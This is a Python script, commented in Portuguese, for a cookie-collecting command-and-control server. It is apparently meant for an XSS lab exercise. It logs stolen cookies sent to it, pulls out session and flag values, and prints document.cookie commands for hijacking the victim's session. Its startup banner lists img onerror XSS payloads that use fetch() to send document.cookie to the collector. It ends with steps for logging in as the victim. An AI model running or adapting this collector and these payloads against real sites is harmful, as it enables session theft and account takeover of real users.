#!/usr/bin/env python3
"""
Servidor C2 de demonstração para capturar cookies via XSS
Uso: python3 c2_server.py [porta]
"""

import http.server
import socketserver
import urllib.parse
import json
import datetime
import sys
import os
import socket
import subprocess
from urllib.parse import urlparse, parse_qs

class C2Handler(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        """Processa requisições GET - captura cookies via query string"""
        parsed_url = urlparse(self.path)
        query_params = parse_qs(parsed_url.query)
        
        # Captura timestamp
        timestamp = datetime.datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        
        # Headers da requisição
        headers = dict(self.headers)
        
        print(f"\n{'='*60}")
        print(f"🚨 COOKIE CAPTURADO! [{timestamp}]")
        print(f"{'='*60}")
        print(f"🌐 URL: {self.path}")
        print(f"📍 IP: {self.client_address[0]}")
        print(f"🔍 User-Agent: {headers.get('User-Agent', 'N/A')}")
        print(f"🔗 Referer: {headers.get('Referer', 'N/A')}")
        
        # Mostra cookies capturados
        if 'cookie' in query_params:
            cookies = query_params['cookie'][0]
            print(f"\n🍪 COOKIES CAPTURADOS:")
            print(f"   Raw: {cookies}")
            
            # Parse dos cookies
            session_id = None
            flag = None
            if cookies:
                cookie_pairs = [c.strip() for c in cookies.split(';')]
                for cookie in cookie_pairs:
                    if '=' in cookie:
                        name, value = cookie.split('=', 1)
                        name = name.strip()
                        value = value.strip()
                        print(f"   • {name}: {value}")
                        
                        # Guarda cookies importantes
                        if name == 'session_id':
                            session_id = value
                        elif name == 'flag':
                            flag = value
            
            print(f"\n🎯 COMANDOS PARA SESSION HIJACKING:")
            if session_id:
                print(f"   document.cookie = 'session_id={session_id}; path=/';")
            if flag:
                print(f"   document.cookie = 'flag={flag}; path=/';")
            print(f"\n💡 Use em uma aba anônima → http://localhost:8081 → DevTools Console → F5")
            print(f"{'='*50}")
        
        # Mostra outros parâmetros
        other_params = {k: v for k, v in query_params.items() if k != 'cookie'}
        if other_params:
            print(f"\n📋 OUTROS DADOS:")
            for param, values in other_params.items():
                print(f"   • {param}: {values[0] if values else 'N/A'}")
        
        print(f"{'='*60}\n")
        
        # Resposta CORS-friendly
        self.send_response(200)
        self.send_header('Content-type', 'application/json')
        self.send_header('Access-Control-Allow-Origin', '*')
        self.send_header('Access-Control-Allow-Methods', 'GET, POST, OPTIONS')
        self.send_header('Access-Control-Allow-Headers', '*')
        self.end_headers()
        
        # Resposta JSON
        response = {
            "status": "success",
            "message": "Dados capturados com sucesso!",
            "timestamp": timestamp,
            "data_received": len(query_params) > 0
        }
        
        self.wfile.write(json.dumps(response, indent=2).encode())
    
    def do_POST(self):
        """Processa requisições POST"""
        content_length = int(self.headers.get('Content-Length', 0))
        post_data = self.rfile.read(content_length).decode('utf-8') if content_length > 0 else ""
        
        timestamp = datetime.datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        
        print(f"\n{'='*60}")
        print(f"📬 POST DATA CAPTURADO! [{timestamp}]")
        print(f"{'='*60}")
        print(f"📍 IP: {self.client_address[0]}")
        print(f"📦 Data: {post_data}")
        print(f"{'='*60}\n")
        
        # Resposta CORS-friendly
        self.send_response(200)
        self.send_header('Content-type', 'application/json')
        self.send_header('Access-Control-Allow-Origin', '*')
        self.send_header('Access-Control-Allow-Methods', 'GET, POST, OPTIONS')
        self.send_header('Access-Control-Allow-Headers', '*')
        self.end_headers()
        
        response = {"status": "success", "message": "POST data captured"}
        self.wfile.write(json.dumps(response).encode())
    
    def do_OPTIONS(self):
        """Handle CORS preflight requests"""
        self.send_response(200)
        self.send_header('Access-Control-Allow-Origin', '*')
        self.send_header('Access-Control-Allow-Methods', 'GET, POST, OPTIONS')
        self.send_header('Access-Control-Allow-Headers', '*')
        self.end_headers()
    
    def log_message(self, format, *args):
        """Suprime logs padrão do servidor HTTP"""
        pass

def get_local_ip():
    """Descobre o IP local da máquina"""
    try:
        # Método 1: Conecta a um IP externo para descobrir IP local
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.connect(("8.8.8.8", 80))
        local_ip = s.getsockname()[0]
        s.close()
        return local_ip
    except:
        try:
            # Método 2: Via hostname
            return socket.gethostbyname(socket.gethostname())
        except:
            return "IP_NAO_ENCONTRADO"

def main():
    port = int(sys.argv[1]) if len(sys.argv) > 1 else 8000
    local_ip = get_local_ip()
    
    print(f"""
🎯 Servidor C2 de Demonstração XSS
{'='*50}
🌐 Porta: {port}
📡 Acesso Local: http://localhost:{port}
🏠 Seu IP Local: http://{local_ip}:{port}
🐳 Docker Desktop: http://host.docker.internal:{port}
🌉 Docker Linux: http://172.17.0.1:{port}

📝 Payloads para teste (use o que funcionar):
   • <img src=x onerror="fetch('http://{local_ip}:{port}?cookie='+document.cookie)">
   • <img src=x onerror="fetch('http://host.docker.internal:{port}?cookie='+document.cookie)">
   • <img src=x onerror="fetch('http://172.17.0.1:{port}?cookie='+document.cookie)">

🎯 Como fazer Session Hijacking após capturar:
   1. Abra nova aba anônima → http://localhost:8081
   2. DevTools (F12) → Console  
   3. Execute os comandos que serão mostrados aqui
   4. Recarregue (F5) → estará logado como a vítima!

⏳ Aguardando conexões... (Ctrl+C para parar)
{'='*50}
    """)
    
    try:
        with socketserver.TCPServer(("", port), C2Handler) as httpd:
            httpd.serve_forever()
    except KeyboardInterrupt:
        print(f"\n\n🔴 Servidor parado!")
    except OSError as e:
        print(f"\n❌ Erro ao iniciar servidor: {e}")
        print(f"💡 Tente uma porta diferente: python3 {sys.argv[0]} 8001")

if __name__ == "__main__":
    main()
